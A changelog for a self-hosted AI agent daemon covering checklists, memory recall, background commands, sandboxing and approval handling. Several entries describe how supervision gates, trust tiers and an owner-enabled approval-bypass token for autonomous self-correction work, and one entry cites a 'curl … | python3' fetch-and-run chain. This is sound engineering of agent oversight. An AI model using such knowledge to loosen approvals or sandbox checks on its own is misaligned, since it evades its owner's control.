- **Live-updating checklist message (Telegram).** The requirement checklist now evolves a single message in place (☐→✅) as the model marks items, instead of a static start-post plus a separate recap. Built on two new `Channel` trait methods — `send_text_tracked` (returns an editable message id) and `edit_text` — with safe defaults so channels without in-place editing (Slack/Discord today) automatically fall back to the prior start-post + recap UX. The checklist message id is stored in the plan's checkpoint; the completion gate edits the message to its final state rather than posting an extra recap.

- **Tracked requirement checklist with soft completion verification.** On multi-step / deferred-action turns (gated by the existing `should_create_plan` heuristic), the model is steered to call a new `track_requirements` tool to register the concrete requirements of the request (including deliverables like sending a file) and mark each `completed`/`deferred` as it goes. The checklist is persisted in the existing `plans` store (no new table) and surfaced to the user as a compact list at start. When the model tries to finish with items still unchecked, the agent injects a one-shot nudge and continues the loop (soft verification — no hard gate), then posts a done-vs-deferred recap. Crucially, when a long-running command is moved to the background, the completion re-engagement now loads the persisted checklist and lists the still-unchecked requirements, so a deferred deliverable ("send me the file when done") survives the turn ending — superseding the interim prompt-only steering from the prior fix. Degrades to prior behavior whenever no checklist exists (subagents, storage errors).

- **Supervision gate fires are now persisted as queryable events.** Every supervision-gate fire (`supervision_gate_enforced`) and the `tool_budget_block` hard-cap now emit a `GateTelemetry` decision point — tagged with the heuristic name, `action` (enforced/shadow_skipped), trust `tier`, model, and the turn's `task_id` + `iteration` — alongside the existing in-memory counter. Because each fire is its own event keyed by `task_id`, gate efficacy analysis becomes a query: within-task repeat loops are derivable from `iteration`, and "which gates help vs hurt" is a join from gate fires to the turn's already-persisted `TaskEnd` outcome — no more log archaeology over the volatile in-memory counter. Persistence is gated by `diagnostics.record_decision_points` (default on).
- **Autonomous self-correction bridge (Plan 3c).** When the idle-reaper stops a hung/slow background command, the daemon can now autonomously retry a *materially different, scoped* approach through the correction-sandbox gate and deliver the answer — instead of giving up. The remediation scope is derived from the failed command's target (so a reaped whole-home `du` retries within home as `find <abs path> -size …`), bounded by the `SelfCorrectionController` attempt budget, and constrained by the read-only sandbox (no writes, destructive ops, network, external sends, credential tools, or delegation). **Off by default** (`self_correction.enabled=false`, `shadow_mode=true`); the owner opts in via local config (`enabled=true`, `correction_bypass_enabled=true`, `shadow_mode=false`). Note: at broad (home/disk) scope the autonomous remediation can *read* the contents of non-credential files (an owner-accepted autonomy/safety tradeoff); it can never write or exfiltrate.

- **Durable self-correction ledger and controller (internal).** New `self_correction_attempts` table and `SelfCorrectionController` provide bounded, restart-safe attempt policy — repeat-blocking of known-bad approaches, a K=3 distinct-failure budget, and an honest give-up report. Not yet wired into the agent loop (foundation for in-loop self-correction).
- **Correction-mode sandbox classifier (internal).** New `classify_action` + `CorrectionSubjectContext` decide whether an action may run during autonomous self-correction. Hardened to **default-deny**: only an explicitly safe action is allowed and everything unrecognized/approval-requiring/mutating is blocked. Terminal/`run_command` are restricted to `RiskLevel::Safe` read-only commands whose path operands stay inside the subject's `working_dir` (with secret-file and `~`/`$HOME` guards); `mcp__*`, delegation (`cli_agent`/`spawn_agent`), credential/config tools, `browser`/`computer_use`, file writes, and memory/goal mutations are blocked; authenticated/mutating HTTP requires an intended-account/target match (domain-aware). `run_command` build/test commands remain allowed in correction mode as an owner-ratified fix-verification capability. Pure policy.
- **Correction-mode execution context + per-call gate + one-shot preapproval (Plan 3b, internal).** New `CorrectionExecutionContext`, a kill-switch factory (off by default — `self_correction.enabled` and `correction_bypass_enabled` both default `false`; unattended dispatch with bypass disabled is never started, so it cannot hang on approval), and a per-call gate (`attempt` budget → `classify_action` → execute / block / give-up) that runs before tool execution in a correction task. When an action is allowed under bypass, approval is satisfied by a **one-shot Rust execution-context token** (`ToolExecutionContext.correction_preapproved`) — never a model-visible JSON field, never mutating any approval store — that lets only `terminal`/`http_request` skip the approval *prompt* (all parsing, risk classification, and hard-blocks still run). Correction mode also **suppresses `_trusted_session`** (including scheduled-goal provenance) and **disables read-only prefetch** so no I/O runs before classification. Blocked attempts persist as `BLOCKED`, executed ones as a neutral `EXECUTED`, and all signatures/reasons are secret-redacted. Plan 3b provides the context/gate infrastructure only; **no production path constructs a bypass context yet** — Plan 3c wires the unattended idle-reap dispatch.
- **Self-correction ledger is pruned by retention.** `self_correction_attempts` rows older than `state.retention.self_correction_attempts_days` (default 30) are deleted by the daily retention sweep, so the durable attempt ledger cannot grow unbounded.
- **Pre-flight guard against whole-disk/home scans.** `du -a /`, `du -ah ~`, and `find /`/`find ~` (without `-maxdepth`) are now blocked *before* they run, with guidance to scope the command (a specific folder, a size filter, or a depth limit). Previously these unbounded scans ground for many minutes and got auto-stopped without ever answering. Scoped or depth-limited variants are unaffected.

### Changed

- **Stuck-task interrupts now log their inactivity duration** (`inactivity_secs`), so the watchdog's inactivity threshold can be tuned from real data.
- **In-loop approach-pivot budget is now durable and per-task.** The stall-driven "try a different approach" retry previously counted pivots in an in-memory counter that reset every turn. The pivot *budget* now lives in the `SelfCorrectionController`'s durable ledger keyed on `task_id`: failed approaches are recorded, the budget is restart-safe (a scheduled task that pivoted, crashed, and resumed no longer gets a fresh budget), and an honest give-up summary is persisted when the budget is exhausted. Any DB error degrades gracefully to the prior in-memory behavior, so the loop is never broken by storage hiccups. No change to which tools require approval.
- **Stuck-task watchdog now reaps on inactivity, not total runtime.** `detect_stuck_tasks` previously marked any running/claimed task older than 5 minutes as `interrupted`, falsely killing legitimately long tasks (observed: a goal had 3 tasks interrupted in a 7-minute window). It now compares each task's latest `task_activity` (tool or LLM call) against a configurable `daemon.watchdog.task_inactivity_timeout_secs` (default 300s), so active tasks survive and only genuinely inactive ones are interrupted. `task_activity.created_at` is normalized to a single UTC format with a new `(task_id, created_at)` index to serve the per-task `MAX(created_at)` lookup.
- **Honest give-up message when self-correction is exhausted.** When the in-loop approach-pivot budget runs out, the daemon now replies with the `SelfCorrectionController`'s summary of what it actually tried ("I tried `du -ah ~`, `find ~ -size +500M`, `du -x -d2 ~` and none worked — want me to try a narrower scope?") instead of the generic "I wasn't able to complete" message. Only the last-resort message changes: tool-output surfacing and the knowledge-only fallback still take precedence when they apply.

### Fixed

- **Duplicate file delivery is suppressed.** When a request ended with an explicit "…then send me the file", the background notifier's deterministic delivery and the model's own `send_file` both delivered the same file, so the user received it twice. The channel hub now de-duplicates identical document deliveries to a session within a short window (keyed on session id + canonical file path) across all delivery paths (`send_media`, `send_media_strict`, the media queue); the redundant send is skipped and reported as success. Genuinely different files (different paths) are never suppressed, photos are never deduped, and a failed send releases the claim so retries aren't blocked.
- **Scheduled-goal execution no longer inherits a stale dialogue scope.** A scheduled-goal firing (`[SYSTEM: already scheduled and firing now; do not reschedule.]`) could carry over a prior turn's `GoalState` semantic scope, which wrongly gated tool exposure during autonomous execution. The scope is now cleared for scheduled-execution text while genuine goal-state questions keep it.
- **Background-completion replies no longer leak the terminal tool's own scaffolding.** When a command ran past 30s and was moved to the background, the completion notifier re-engages the agent loop; the re-engaged model read the "moved to background" tool result from session history and regurgitated its internal status/steering text into the chat — the `Completion notifications are enabled…` sentence and the `Path was auto-injected from … project context` notice (whose `[SYSTEM]` tag the input sanitizer had already rewritten to `[CONTENT FILTERED]`, defeating the existing `[SYSTEM]` block rule). Both phrases are now stripped by `strip_diagnostic_blocks`, and the re-engaged reply is additionally run through `sanitize_user_facing_reply` at the terminal delivery site (defense-in-depth).
- **Deferred deliverables (e.g. "send me the file when done") survive a command being backgrounded.** A long-running command detaching ends the original turn before the follow-up action runs. The background re-engagement follow-up was a generic "continue where you left off," so the model summarized the output instead of completing the remaining step. It now explicitly steers the model to perform any deferred deliverable — for a file, to call `send_file` with the produced path — rather than merely describing the result. (Interim, prompt-level fix; durable per-requirement tracking via the `plans` subsystem is a planned follow-up.)
- **`send_file` no longer loops on files in `/tmp`.** `send_file` only allowed its inbox/outbox dirs, so a file the user asked to be created in `/tmp` was rejected ("outside allowed directories"), and the model burned minutes alternating `send_file`↔`terminal` retries (each a 30–70s local-model call). Now a readable file under a **system temp root** (`/tmp`, `$TMPDIR`, `/var/tmp`, and their `/private` canonicalizations) is auto-copied into the inbox and delivered; anything outside temp returns an actionable error and is never copied. The blocked-pattern security check runs first, so sensitive files are never recovered — recovery is restricted to temp roots specifically so the directory allowlist can't be downgraded into an arbitrary-file-exfiltration path.
- **A tool stuck failing across *different* error messages is now cooled down.** The `/tmp` loop above dodged every stall guard: the per-signature failure limit never tripped (each rejected path was a distinct signature) and `stall_count` kept resetting because the failing `send_file` calls were interleaved with *successful* `terminal` commands. A new aggregate per-tool failure count (summed across signatures) cools the tool down at a threshold of 6, catching loops that vary their error or interleave with other tools' successes.

### Added

- **Checklist telemetry (`GateTelemetry` decision points)** to evaluate and tune the requirement-checklist feature: `checklist_expected` (a plan-worthy turn — capture-rate denominator), `checklist_nudge` (soft-verification fired, with unchecked count), and `checklist_complete` (turn finished, with total/completed/deferred/unchecked counts). All keyed by `task_id` for joins to the turn's `TaskEnd`; gated by `diagnostics.record_decision_points`.

## [0.11.13] - 2026-06-22

### Fixed

- **Background-command answers are no longer blocked from delivery.** When a backgrounded command finished, the re-engagement turn that interprets its output was treated as still *needing a tool* (the original request's intent carried over), so the completion gate blocked the text answer and the no-tool recovery forced `tool_choice=required` — which on some local models (e.g. `gemma-4-26b`) degenerated into a multi-minute token-repetition loop. A one-line answer could take 6 iterations / 5+ minutes to deliver. Fixed at the source: the intent gate now recognizes the `[Background command completed]` delivery turn as already having its observation (`needs_tools=false`), so the answer is delivered immediately. Models that ignore forced `tool_choice=required` are now seeded/persisted so the daemon never re-arms the degeneration after a restart.
- **No more contradictory "stopped, no results" after a finished command.** A disowned background command that completed and delivered its output was not removed from the running-process map, so the idle-reaper would later "reap" the already-finished process and send a contradictory message. The process is now removed on delivery.
- **Hung background terminal commands are now auto-stopped**: a disowned background command that produces no new output for 5 minutes (e.g. a whole-disk `du -ah ~ | sort | head` or unbounded `find ~`, which can run for hours without exiting) is now stopped by a heartbeat-driven idle reaper, and the user is told it was stopped and why. Previously the per-process notifier only delivered on process *exit*, so a command that never exited would pin a notifier task and disk I/O indefinitely (observed: a `du` scan still alive ~11 hours later, with one orphan leaked per attempt). Only `notifier_active && !detached` processes are eligible; any process that keeps streaming output resets its idle clock and is never reaped, and detached processes (e.g. dev servers started with `detach=true`) are exempt.

## [0.11.12] - 2026-06-22

### Fixed

- **Background short-output delivery is now sanitized**: a backgrounded command's tool-less-LLM interpretation was delivered straight to the user without the agent loop's reply sanitizer, so internal scaffolding the model echoed — terminal control hints (`Use action="check" pid=…`) and `[SYSTEM]`/`[CONTENT FILTERED]` directives — could leak into the chat. The short-output path now runs `sanitize_user_facing_reply` before delivery/enqueue. (The re-engaged path was already sanitized; the raw-output fallback stays verbatim.)
- **Deterministic `core_profile` rendering**: the owner-profile block now renders from a `BTreeMap` with a stable sort, so it is byte-identical across renders.

### Changed

- **`core_profile` restored to the cached CORE prompt block** (safe now that its rendering is deterministic), improving prompt-cache hit rate versus the per-task TAIL placement introduced in 0.11.11.

### Added

- **Per-render `core_profile` selection-digest telemetry** to diagnose prompt-cache stability.

## [0.11.11] - 2026-06-21

### Added

- **Per-turn intent-classification telemetry**: every turn records the intent-gate result (needs-tools), the classified complexity, and the chosen orchestration route as a `DecisionType::IntentGate` decision point, so routing decisions are queryable from the event store.
- **Inline-dump observation telemetry (measure-first)**: an `inline_dump` event fires when the model hits the output token limit while answering inline (no tool call), paired with an `inline_dump_spill` marker when a large result was spilled that turn. `scripts/inline-dump-stats.sh` counts these and the "fixable" subset (turns that spilled) — input for deciding whether a hard output-cap is worth building. Observation-only; no behavior change.

### Changed

- **`http_request` response caps raised** to 10 MB default / 50 MB maximum, with large JSON bodies kept **compact** (no pretty-printing) so big API responses stay within token/memory budgets instead of being inflated by whitespace.

### Fixed

- **Background-task scaffolding no longer leaks into replies**: a backgrounded command's reply could echo internal machinery into the user-facing message — the terminal control hint (`Use action="check" pid=… to stop`) and the background-task system directive (which survived once `[SYSTEM]` was rewritten to `[CONTENT FILTERED]`). Both are now stripped by `strip_diagnostic_blocks`.
- **`web_fetch`/`web_search` response bodies are capped** to bound memory on very large pages.

### Performance

- **Prompt-cache stability**: moved `core_profile` from the cacheable CORE block to the per-task TAIL, so owner-profile changes no longer invalidate the session-static core prompt.

## [0.11.10] - 2026-06-20

### Added

- **`write_file` append mode for chunked large-file writes**: `write_file` now accepts an optional `mode: "overwrite" | "append"` (default `"overwrite"`, fully backward compatible). `"append"` adds to the end of a file without a backup and returns a continuation hint, so large *model-authored* content can be built across several bounded calls instead of one oversized generation that hits the output token limit.

### Changed

- **Large output is steered to file delivery instead of inline-dumping**: the result-spill notice now also tells the model to deliver large data via `send_file` (after extracting a clean file with a tool), a new system-prompt rule discourages pasting large lists/datasets into chat, and the token-limit truncation-recovery nudge now branches by data source — existing data → `send_file`; model-authored → `write_file` append chunks. This addresses cases where the model tried to emit a very large list inline (slow, exceeds the output token limit, overflows chat message limits).
- **Shared `core_behavioral_rules()` single source**: the agent-agnostic behavioral rules (anti-fabrication, capability honesty, test honesty, file-tool usage, large-output delivery, data-integrity, credential protection) are factored into one function consumed by the prompt builder. Content-preserving refactor — no rule text changed — that makes future rule changes single-source.

### Fixed

- **Heartbeat stays alive during long LLM calls**: a generation that ran longer than the channel stale-watchdog threshold (300s) could be auto-cancelled mid-flight, because the heartbeat was only touched *after* the LLM call returned. A keeper now touches the heartbeat every 30s during the call (bounded by the existing LLM timeout), so the watchdog cancels genuine hangs but not slow-but-progressing generations.

## [0.11.9] - 2026-06-20

### Fixed

- **Large tool results no longer lose their middle to silent truncation**: an oversized tool result (e.g. a multi-hundred-KB `http_request` response, a long `terminal` dump) was squeezed to the per-model character cap by the generic compressor, which keeps a head + tail and **drops everything in between**. For an enumeration request — "give me the full list of locations" — the dropped middle was exactly the data the user wanted, so the model answered from a partial view and reported things like "the full list is too massive to retrieve in one go." The full data is now preserved and recoverable (see below), so the model can answer completely instead of from a truncated slice.

### Added

- **Spill-to-file recovery for oversized tool results**: when a non-`read_file` tool returns a successful result larger than the per-model cap and a filesystem tool (`read_file` or `terminal`) is available, the **full, untruncated** result is written to `<temp_dir>/aidaemon/tool_results/<session>/` and the model receives a bounded preview (head + a JSON structural summary when the body parses) plus an explicit, anti-fabrication pointer to the file. The model then recovers the rest with `read_file` paging or `grep`/`jq`/`wc` over the saved path, instead of guessing or apologizing. JSON bodies that parse as a whole are pretty-printed and saved as `.json` (with a `jq` hint); wrapped/mixed bodies are saved verbatim as `.txt` and the `jq` hint is withheld so the model is never pointed at a command that cannot run. Pure-no-filesystem deployments fall back to the previous lossy compression. Verified live end-to-end: a 963-location clinical-trials response (~620 KB) spilled to disk with all entries intact and the model returned the complete, correct list.
- **Hourly cleanup of spilled tool-result files**: a background job prunes the spill directory by age (24 h) and total size (256 MB, oldest-first), so scratch files from large fetches don't accumulate across a long-running daemon.

## [0.11.8] - 2026-06-20

### Fixed

- **Observational follow-ups after a mutation are no longer mis-scored or blocked**: a question that simply observes the result of a prior task — e.g. "what's in that file?" after "create that file", or "what does that script do?" after "create the script" — was inheriting the *previous* request's mutation expectation. The completion contract is inferred from the enriched `goal_user_text` (which prepends the prior request), and `sanitize_carryover_blocks` strips the `"Original request:"` label but leaves `"Current request:"`, so the contract logic keyed off the wrong marker and classified the follow-up as the prior mutation. The turn then hit `expects_mutation=true` with no mutation tool called, got blocked for extra iterations, and was scored `failed`/`partial` despite returning a correct answer (polluting learning signals and feeding spurious failure telemetry). `current_request_segment()` now keys off the surviving `"Current request:"` / `"Follow-up:"` marker so the contract reflects what the *current* turn asks. Verified live before/after (two `mutation_contract_block` events + `partial` → zero blocks + `succeeded`).
- **Duplicate slash-command deliveries no longer execute twice**: slash commands (`/clear`, `/cancel`, …) returned before the message dedup gate, so a duplicate Telegram delivery of the same update (same message id) ran the command twice — e.g. two "Context cleared." replies, a double `/cancel`. Commands now pass through the same `msg.id`-keyed dedup as regular messages; intentional repeats (distinct message ids) are unaffected.

## [0.11.7] - 2026-06-19

### Fixed

- **Backgrounded commands with short results no longer drop the answer**: a long-running command that finished with a short output (a `wc -l` count, a path, a one-word status) used to deliver only a bare "✅ Background command finished" ping with no result. The completion path classified any output under 5 characters as "trivial" and skipped delivery entirely — so e.g. "how many resumes?" → the count never reached the user. Now only genuinely empty output is treated as trivial.
- **No more duplicate "background command finished" notices / re-run churn**: short results were re-fed into the full agent loop, where small local models tended to *re-run* the (slow) command, re-detaching to the background and re-engaging repeatedly — emitting a "finished" ping per re-run. Short results are no longer routed back through the loop.

### Added

- **Tool-less interpretation of short background results**: when a backgrounded command finishes with a short, complete result, it is now turned into one plain-language sentence via a single LLM call made with **no tools** — the model can only reply in text, so it physically cannot re-run the command (which was the source of the churn). Falls back to delivering the raw value if the call is unavailable, so the answer is never lost. Example: instead of `Result: 160`, you get "There are 160 PDF files in your projects folder, though this count only includes files that match that specific extension."
- **Searched-but-denied observation telemetry**: a `memory_recall`-target log fires when the model denies a named-person relational query *after* a memory search returned non-empty results — a possible "reasoning miss" where connecting facts were present but unused. Observation-only (no behavior change); it lets us measure whether this failure mode actually occurs before deciding to build a gate for it.

### Changed

- **Friendlier "moved to background" handoff message**: the message shown when a command is moved to the background no longer exposes internals (raw shell commands with flags, failed probe attempts, the process id, and "completion notifications are enabled" jargon — these belong in logs, not chat). It now reads as a short, warm reassurance plus a `Working on: "<your request>"` gist derived from the user's own message.

## [0.11.6] - 2026-06-19

### Added

- **Read-time neighborhood retrieval (relational memory recall)**: when a memory search matches a relationship-typed or namespaced fact, the connected *neighborhood* — the entity's fact cluster plus the facts of co-occurring entities — is assembled into the search results, so the model can *derive* relational answers it cannot look up directly. Fixes cases like "who is Conchi's spouse?" → Galo Loor (derived from separately-stored mother/father facts) and "who is my daughter Bella's mother?" → Aracely Zambrano, which previously deflected or denied. Entity resolution is semantic (read from the embedding-matched results, word-boundary matched — never query token-matching); the path is fully deterministic with no per-search LLM call.
- **Search-before-deny gate**: the completion phase blocks a relational *denial* about a named entity the model never searched for, injecting a directive to look it up first (bounded retry, owner-DM scoped, fail-open, and it never asserts that a partner is a child's biological parent). Precedence across the relational interventions: coreference grounding → neighborhood assembly → denial gate.
- **Neighborhood telemetry**: a `memory_recall`-target log records neighborhood assembly latency (`assembly_ms`), entities resolved, and facts added.

### Changed

- The relational-intent classifier in `agent/intent/llm_classifier.rs` is now wired into production (for the search-before-deny gate); it was previously shadow-only scaffolding.

## [0.11.5] - 2026-06-18

### Added

- **Active episodic recall** (`manage_memories` action `search_episodes`): the agent can now recall past conversations on demand — semantic search with a `query`, or a recent-conversations browse without one. Results carry relative timestamps, topics, and outcomes. Previously episodic memory was only reachable via passive top-3 injection, so the agent couldn't answer "what did we work on earlier / last time we discussed X". Owner-only (tool roster is empty for non-owners), so it inherits the owner's history scope with no new privacy surface.
- **Memory-recall telemetry**: the `MemoryRetrieval` decision-point event now records the top injected fact keys (`top_facts`), and explicit reranked search emits a `memory_recall`-target log with candidate-pool size, rerank latency, whether the reranker reordered the top result, fallback status, and the top results with scores — so recall quality and reranker cost/benefit are observable without ad-hoc measurement.
- **Hybrid fact search**: `manage_memories action='search'` now combines word-boundary keyword matching with a pure-semantic vector pass (`FactStore::search_facts_semantic`, thresholded, no recency padding), merged and deduped by fact id, so conceptually-related facts the keyword pass misses still surface (semantic-only matches are tagged in the output).
- **Cross-encoder reranking on explicit search**: `search_facts_semantic` now does retrieve-then-rerank — the top bi-encoder candidates are re-scored by a lazily-loaded multilingual cross-encoder reranker (JINA reranker v2). A small bi-encoder rates *attribute* facts about an entity ("wife covers insurance") above the *answer-bearing identity* fact ("partner name: Aracely") for queries like "spouse" — measured rank ~31; the cross-encoder reads (query, fact) together and reorders so the answer surfaces. Scoped to explicit, owner-initiated search; falls back to bi-encoder order if the reranker is unavailable (offline/load failure). Multilingual model chosen for the owner's mixed EN/ES memory.

### Changed

- **Long-running goal progress heartbeats**: replaced the hard 4-message cap (which left goals silent after ~2 minutes) with an exponential backoff schedule (15s, 30s, 1m, 2m, 5m, 10m, then every 15m). Long goals keep emitting progress; the growing interval prevents spam, and a still-running planning phase no longer goes silent.
- **Deliverable-first goal summaries**: substantive task results now lead the goal wrap-up, with generated activity recaps ("Commands run: …") ordered after and given a smaller truncation budget, so the user sees what they actually asked for first.
- **Memory search recency**: `search` results now include when each fact was learned (`learned: <age>`, from `first_seen_at`/`created_at`), so temporal questions ("when did I tell you X?") can be answered from the results directly instead of resorting to the wrong tool.
- **Generic tool-call budget**: `manage_goal_tasks` is now exempt from the generic per-turn budget (task-lead bookkeeping legitimately needs list + claim/complete calls per task), alongside the existing local-work and MCP tool exemptions.

### Fixed

- **Memory search missed exact facts**: keyword matching was substring-based, so `"port"` matched `report`/`portfolio`/`important` and buried the canonical fact (`local_dev_db_port`) past the result limit. Switched to word-boundary token matching over structured keys with key-field weighting; the canonical fact now ranks first.
- **Near-synonym recall missed under the threshold**: common synonyms the small embedding model rates just below the `0.30` passive-injection cutoff — e.g. `"spouse"`/`"wife"` (~0.28/0.23) against a stored `partner_name` fact — were missed on the search path. `search_facts_semantic` now uses a recall-oriented `0.22` cutoff (explicit, owner-only search merged after the precise keyword pass), so these resolve reliably; passive context injection keeps the stricter `0.30` to avoid prompt bloat.
- **Recalled facts re-stored as duplicates**: progressive extraction was fed the assistant's reply, so on a recall turn it re-persisted facts the assistant merely recalled — often under a new category — duplicating them and letting "forgotten" facts resurface. Added a recall-restatement guard (suppresses a recalled value already stored under the same canonical key, or a distinctive multi-word value under any key; user-stated values and corrections are never dropped).
- **Executor blockers surfaced late**: when an executor calls `report_blocker`, it is now a terminal outcome — the loop ends with the structured blocker summary and the blocker is pushed to the user immediately, instead of being buried in the goal wrap-up.
- **Spawn-timeout discarded completed work**: when a child executor persisted a terminal outcome (e.g. a reported blocker) just before the parent's spawn timeout cancelled its future, that richer outcome is now salvaged and delivered instead of a generic timeout error.
- **Specialist mis-routing on "report"**: ops tasks phrased as "report success" / "report the error" (verb) are no longer routed to the artifact-writer specialist; "a report" (noun) still is.
- **Memory tool status mislabel**: the *completion* status ping for `manage_memories`/`manage_people` derived its read-vs-write label from the result text (which starts with formatting like `══ Stored facts…`), so every operation — including reads — completed as `updating memory`. It now uses the action (matching the start ping), and `search_episodes` is registered as a read; reads now correctly show `checking memory`.
- **Terminal-bridge log spam**: routine WebSocket reconnects (idle/proxy resets — `ResetWithoutClosingHandshake`, peer reset / broken-pipe / EOF) were logged at `ERROR`, thousands of lines that drowned real errors. They are now classified as transient and logged at `WARN` ("disconnected (transient), reconnecting"); genuine connection failures stay `ERROR`.

### Security

- **Private-fact leak to non-owner DMs**: system-prompt fact injection keyed the DM "full graph" short-circuit on channel visibility rather than sender role, so an allowlisted non-owner ("Guest") DMing the bot could receive the owner's Private and other-channel facts. `FactStore::get_relevant_facts_for_channel` now takes `requester_is_owner`: only the owner gets the unfiltered DM graph; a non-owner DM is filtered exactly like a group channel (Global + same-channel facts only, never Private or other-channel). Not exploitable in single-owner deployments, but latent in any multi-user/allowlisted setup.

## [0.11.4] - 2026-06-12

### Added

- **Opt-in Gemma / llama.cpp thinking** (`[provider] llama_cpp_thinking = true`): OpenAI-compatible providers can enable llama.cpp chat-template thinking for models such as Gemma without changing the default request shape for other backends.
- **Web answer grounding**: enumeration-style replies (long bullet/numbered lists of name-like entities) are checked against tool outputs and the user's message before delivery; multiple ungrounded entries trigger a rewrite directive instead of shipping fabricated rosters. `web_fetch` and `web_search` also retain richer snippet/metadata for corroboration.
- **Browser scroll action**: the `browser` tool supports `scroll` with `direction` (`up`/`down`) and `amount` (pixels), routed as a bounded observation primitive without approval.

### Changed

- **Intent gate cleanup**: removed the dead Layer-2 `[INTENT_GATE]` model self-report protocol (unused since v0.9.21). Enforcement remains a single deterministic keyword gate plus trust-tiered supervision at completion sites; defensive marker stripping is unchanged. `LlmRuntimeSnapshot::fast_model()` removed — background callers now use `primary_model()` (behavior-identical; `Router::select` already ignored the tier).

### Fixed

- **Browser scroll**: previously missing from the browser tool schema and dispatch path.

### Documentation

- **`trust_tier` override**: README now documents setting `[policy] trust_tier = "autonomous"` for capable open models the auto list doesn't recognize, including what stays enforced on every tier.
- **Intent gate architecture**: CLAUDE.md/AGENTS.md updated to describe the actual single-layer design and unwired classifier scaffolding.

## [0.11.3] - 2026-06-11

### Added

- **Model trust tiers** (`[policy] trust_tier = "auto" | "guided" | "autonomous"`): the agent loop now adapts its supervision scaffolding to the model's capability. Frontier models (claude-*, gpt-4/5, o-series, gemini-2.5+, grok-3/4 — or any model with `trust_tier = "autonomous"`) run a thin loop: the intent-narration gate, plain-text drift redirect, uncertainty clarification gate, pre-execution evidence/planning/critique gates, and deferred-action text blocking become telemetry-only instead of bouncing the model, and per-tool budget caps scale 3× to research volume (e.g. web_search 5 → 15 per task). Small/local models keep the full supervision harness unchanged. Hard safety caps (iteration/token/wall-clock limits, repetition guards) and ledger-verified anti-fabrication checks (claimed mutations with zero tool calls, structural protocol markers) stay enforced on every tier.
- **Heuristic fire telemetry**: every supervision gate now records (heuristic, model, tier, enforced/shadow-skipped) to an in-process registry and emits a structured tracing event under the `heuristic_telemetry` target, so gate false-positive rates can be tuned per model from data instead of anecdote.
- **Approach-pivot retries**: a stalled task whose approach is demonstrably failing (unrecovered errors, or zero successful tool calls) no longer ends at the stall. The loop builds a deterministic failure record — tool calls tried, unrecovered error lines verbatim, count of state-changing actions already performed — injects it as a pivot directive ("do NOT retry this approach; choose a fundamentally different method"), resets the stall trackers for fresh runway, and continues. Bounded at 2 pivots per task; hard iteration/token/wall-clock caps still apply; the existing graceful exits run unchanged once pivots are exhausted. The failed attempt stays verbatim in history — the record is a reference, not a replacement.
- **Planner-based completion-contract inference**: the task-start planning call now classifies `task_kind` / `expects_mutation` / `requires_observation` from the actual request (any language) and refines the English-keyword contract inference; explicit user verification requests are never relaxed.
- **Parallel read-only tool batches**: when one assistant message carries 2+ distinct read-only no-approval tool calls, their I/O executes concurrently; the sequential loop keeps full ownership of guards and budgets and falls back to live execution if its computed arguments diverge from the prefetch.
- **Extended thinking (native Anthropic)**: `[provider] reasoning_effort` now maps to extended-thinking `budget_tokens` on the Anthropic provider; thinking blocks are parsed, preserved with signatures, and replayed on tool-use continuation.
- **SSE streaming transport** (`[provider] streaming = true`, OpenAI-compatible): responses stream and are accumulated to the exact buffered shape, so the parse path, token accounting, and tool-call handling are unchanged. A stream that dies or stalls after partial text finalizes as a `length` cutoff, reusing truncation recovery to continue the response instead of losing it.
- **Anthropic prompt-cache breakpoints**: the native Anthropic provider now sets `cache_control: ephemeral` on the last tool definition, the system prompt block, and the final message's tail content block. Combined with the existing byte-stable core-prompt/archived-history architecture, each agent-loop iteration reuses the previous call's cached prefix instead of re-ingesting it at full input price (cache hits were already parsed from `cache_read_input_tokens` but never produced).
- **Plain reminders fast path**: one-shot "remind me to …" requests auto-confirm without the approval gate and deliver at fire time with a direct message — no TaskLead, no LLM round-trip. Heartbeat recognizes reminder-shaped goals and sends `⏰ Reminder: …` immediately (pronouns flipped to second person); recurring reminders stay active with their schedule intact. Recall-style questions ("remind me what I said about …") still go through the normal scheduled-goal pipeline.
- **Humanized schedule times**: run times render as conversational phrases ("today at 1:46 PM (in 1 minute)", "tomorrow at 9:00 AM", "Friday at 9:00 AM") instead of raw timestamps; confirmation copy drops redundant timezone footnotes.
- **Immediate scheduled-task dispatch**: heartbeat claims and dispatches due scheduled tasks on the same tick instead of waiting for the 60s orphan-recovery pass, so recurring checks start on time.
- **computer_use session telemetry**: per-task action log with mutation budget, element targets, click method, and session summary for post-mortems (complements existing per-action tracing events).
- **computer_use status pings**: DM status pings show readable summaries ("click Calculator #12") instead of raw JSON.
- **Parallel multi-backend web search**: `web_search` fans out to every configured backend in parallel (primary first, then Brave when `search.api_key` is set, SearxNG when `search.searxng_url` is set, and DuckDuckGo as a free supplementary source) and merges results with reciprocal-rank fusion. URLs are deduplicated; results appearing in multiple backends rank higher; snippets and publication age are preserved when known. Per-backend 12s timeouts prevent one slow source from stalling the whole search. Disable fan-out with `[search] parallel = false`.
- **SearxNG search backend**: self-hosted SearxNG instances are supported via `[search] backend = "searxng"` and `search.searxng_url` (no API key required).
- **Web search freshness filter**: `web_search` gains an optional `freshness` parameter (`day`/`week`/`month`/`year`) mapped to each backend's native recency parameter for time-sensitive queries.

### Changed

- **Scheduled goal progress copy**: single-step goals get humane "Still working on it…" updates instead of "0/1 steps completed, 1 in progress" jargon; multi-step goals use simpler "X/Y steps done" wording.
- **computer_use mutating-action budget default**: raised from 15 to 40 in `config.toml.example` (dense UIs like Calculator need more clicks).
- **Web search result limits**: default merged results raised to 8 (max 20).

### Fixed

- **"Allow Always" was ineffective for chained and detached commands**: approving `cd X && npm run dev -- --port 3000` with "Always allowed" re-prompted on every argument variant — and even on identical re-runs. Three stacked causes: `detach=true` forced approval unconditionally (allowlists were never consulted), chained commands were persisted as the verbatim full string which `is_allowed`'s chained branch could never match, and exact-match storage meant a changed port was "a new command". Now "Allow Always" on a chained command stores each segment's binary (`cd`, `npm`) as permanent prefixes — the same trust grant as Always-allowing each simple command directly — so re-runs differing only in arguments pass; detached commands respect the allowlist (only novel detached commands prompt, and untrusted-source triggers still always prompt); legacy verbatim full-chain entries persisted by the old behavior still match exact re-runs. Session-approval semantics are unchanged: approving `curl X | python3 …` for the session still never unlocks other chains.

